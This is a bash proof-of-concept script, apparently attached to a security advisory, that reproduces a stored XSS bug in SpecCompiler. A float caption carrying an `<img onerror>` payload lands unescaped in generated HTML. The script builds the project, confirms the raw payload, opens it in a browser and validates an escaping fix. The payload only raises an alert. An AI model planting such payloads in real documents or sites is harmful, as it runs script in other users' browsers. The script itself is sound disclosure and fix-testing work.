#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: stored XSS via a float `caption`
# CWE-79 (advisory: 06-stored-xss-float-caption)
#
# A float caption is injected into the generated HTML unescaped; the caption
# breaks out of <figcaption> and the handler runs when the page is opened.
# Use ONLY in an authorized lab.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/xss-caption-poc}"
LUA="${LUA:-lua5.4}"                      # usado só no passo 5 (opcional)
MARKER="${MARKER:-poc-san}"               # marcador do alert exibido no print
PAYLOAD="</figcaption><img src=x onerror=alert('$MARKER')>"

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Projeto com o payload na caption do float"
rm -rf "$WORK"; mkdir -p "$WORK/proj"; cd "$WORK/proj"
cat > project.yaml <<'YAML'
project:
  code: XSS
  name: stored XSS PoC (caption)
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
YAML
cat > doc.md <<MD
# Stored XSS via float caption

\`\`\`src.bash:cap1{caption="$PAYLOAD"}
echo "caption payload"
\`\`\`
MD
cat doc.md

hr "2. Build"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null || true
echo "--- log acima deve citar: Generated html5: build/www/doc.html ---"

hr "3. Evidência — o payload ficou CRU no HTML"
if grep -n "<img src=x onerror" build/www/doc.html; then
  echo ">>> XSS CONFIRMADO: payload cru em build/www/doc.html"
else
  echo ">>> payload não encontrado em doc.html"
fi
echo "index.html (app bundlado) contém o payload: $(grep -c "<img src=x onerror" build/www/index.html 2>/dev/null || echo 0)"

hr "4. Abrir no navegador (para o print do alert)"
URL="file://$WORK/proj/build/www/index.html"
echo "URL: $URL"
opened=0
if [ "${NO_OPEN:-0}" = "1" ]; then
  echo "(NO_OPEN=1 — não abrindo automaticamente; abra a URL acima manualmente)"
else
  for b in firefox chromium google-chrome xdg-open; do
    if command -v "$b" >/dev/null 2>&1; then
      echo "abrindo com: $b"
      "$b" "$URL" >/dev/null 2>&1 &
      opened=1; break
    fi
  done
  [ "$opened" = 1 ] || echo "(nenhum navegador encontrado — abra a URL acima manualmente)"
fi

hr "5. Validação da correção (escapar antes do markup)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$LUA" >/dev/null 2>&1; then
  echo "[skip] '$LUA' não encontrado — instale (apt install lua5.4) ou defina \$LUA=... ."
  echo "       Passo opcional; a reprodução (passos 1–3) não depende dele."
else
"$LUA" - <<'LUA'
local function esc(s)
  return (tostring(s or ""):gsub("[&<>\"]", { ["&"]="&amp;", ["<"]="&lt;", [">"]="&gt;", ['"']="&quot;" }))
end
local p = [[</figcaption><img src=x onerror=alert(1)>]]
local e = esc(p)
print("payload : "..p)
print("escaped : "..e)
print((e:find("[<>\"]") == nil) and "[PASS] payload neutralizado (sem metachar HTML)" or "[FAIL] ainda injetável")
LUA
fi

hr "Done"
echo "Evidência: $WORK/proj/build/www/doc.html  e  $WORK/proj/build/www/index.html"
echo "Cleanup:   rm -rf '$WORK'"
